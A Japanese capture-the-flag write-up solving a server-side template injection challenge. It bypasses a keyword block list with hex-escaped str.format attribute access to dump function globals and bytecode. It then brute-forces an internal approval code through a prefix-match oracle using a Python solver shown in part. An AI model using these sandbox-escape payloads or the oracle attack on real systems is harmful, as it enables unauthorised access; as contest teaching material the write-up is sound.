# 蜃楼海市

お知らせ文面を `{{ 式 }}` で差し込みできる通知配信ポータル
どう見てもSSTI

とりあえずいつもの投げる

```
{{request|attr('application')|attr('__globals__')|...}}
→ import は使用できません / os も __ も禁止
```

`import` `os` `__` `open` `popen` あたりが禁止ワードで弾かれてる
文字列の中なら `__` → `\x5f\x5f` で書けば通りそう

でも属性アクセスまで進むと「差し込み式を評価できません」　色々投げて様子を見る

| ペイロード | 結果 |
|---|---|
| `{{7*7}}` | `49` |
| `{{'\x61\x62\x63'}}` | `abc` |
| `{{7\|8}}` | エラー（`\|` がフィルタ扱い） |
| `{{greet}}` | `<function greet at 0x...>` |
| `{{request}}` / `{{config}}` | エラー |
| `{{greet\|attr('\x5f\x5fname\x5f\x5f')}}` | エラー |

Jinja2 っぽいけど `request` も `config` もない　自作のミニエンジンっぽい
使えるのは `name` / `dept` / `greet` と `str,len,range` くらい
ダンダーへの属性アクセスは実行時に止められてる

## str.format で抜ける

`.` での属性アクセスは見張ってるけど、`str.format` の中でやる属性アクセスは Python 側で勝手に動くので見張れてない
しかも書式文字列はただの文字列なので `\x5f\x5f` で禁止ワードも回避できる

```jinja
{{'{0.\x5f\x5fclass\x5f\x5f}'.format(greet)}}
→ <class 'function'>
```

通った　そのまま globals を丸ごと吐かせる

```jinja
{{'{0.\x5f\x5fglobals\x5f\x5f}'.format(greet)}}
```

わかったこと
- `FLAG_PATH = '/flag.txt'`、`APPROVAL_PATH = '/approval.txt'`
- `DISPATCH_PATH = '/internal/dispatch-6504f666'`
- `SAFE_CALLABLES = {str, len, range, greet}` ← 呼べるのはこの4つだけ
- `BLOCK_WORDS = ['import','exec','eval','compile','open','os','system','popen','subprocess','input','breakpoint']`
- `settings`、`_read_secret`、`internal_dispatch`、`_prefix_match_len` とかいうのがいる

format の中は読み取りしかできないし、呼べる関数も絞られてるので `/flag.txt` を直接読むのは無理そう
内部APIの方を攻める

## 内部APIを読む

```jinja
{{'{0.\x5f\x5fglobals\x5f\x5f[settings].\x5f\x5fdict\x5f\x5f}'.format(greet)}}
```
```
'internal_note': '機密区分(極秘)の通知は内部承認APIで配信承認を受けること。
   エンドポイント: POST /internal/dispatch-6504f666
   (パラメータ: approval_code, to, level)。承認コードは配信管理者に確認。'
```

ロジックも知りたいので `__code__` の `co_consts` / `co_names` を読む

```jinja
{{'{0.\x5f\x5fglobals\x5f\x5f[internal_dispatch].\x5f\x5fcode\x5f\x5f.co_consts}'.format(greet)}}
{{'{0.\x5f\x5fglobals\x5f\x5f[internal_dispatch].\x5f\x5fcode\x5f\x5f.co_names}'.format(greet)}}
{{'{0.\x5f\x5fglobals\x5f\x5f[\x5fprefix_match_len].\x5f\x5fcode\x5f\x5f.co_consts}'.format(greet)}}
```

だいたいこんな感じ

```python
def internal_dispatch():
    approval_code = request.form.get('approval_code', '')
    level = request.form.get('level', '')
    secret = _read_secret(APPROVAL_PATH)
    if approval_code != secret:
        n = _prefix_match_len(approval_code, secret)   # 先頭一致文字数
        return "承認コード不一致(先頭 " + str(n) + " 文字まで一致)", 403
    if level == '極秘':
        return "配信承認: 極秘区分を最終承認。配信管理コード: " + _read_secret(FLAG_PATH)
    ...
```

何文字目まで合ってるか教えてくれる　優しい
1文字ずつ総当たりで確定できる

## 総当たり

`prefix + c` を投げて、一致数が増えたら確定　を繰り返すだけ

```python
URL  = "http://web-04.ctfd.contest/internal/dispatch-6504f666"
MIS  = re.compile(r'先頭\s*(\d+)\s*文字まで一致')

def mlen(code):
    data = urllib.parse.urlencode({'approval_code': code, 'to': 'x', 'level': '極秘'}).encode()
    ...
    m = MIS.search(body)
    return (int(m.group(1)) if m else None), body

prefix = ""
while True:
    for c in charset:
        n, body = mlen(prefix + c)
        if n is None:        # 一致メッセージが出ない = 承認成功
            print(body); exit()
        if n >= len(prefix) + 1:
            prefix += c
            break
```

全文は `solver.py`

```
[*] 確定: a
[*] 確定: a7
...
[*] 確定: a7f3c91e5b028d6
[+] 承認成功: 'a7f3c91e5b028d64'
配信承認: 極秘区分を最終承認。配信管理コード: FLAG{BLOCKLIST_IS_NOT_A_SANDBOX_7C3E9A}
```

禁止ワードはサンドボックスじゃない　flagの通り

# flag
```
FLAG{BLOCKLIST_IS_NOT_A_SANDBOX_7C3E9A}
```
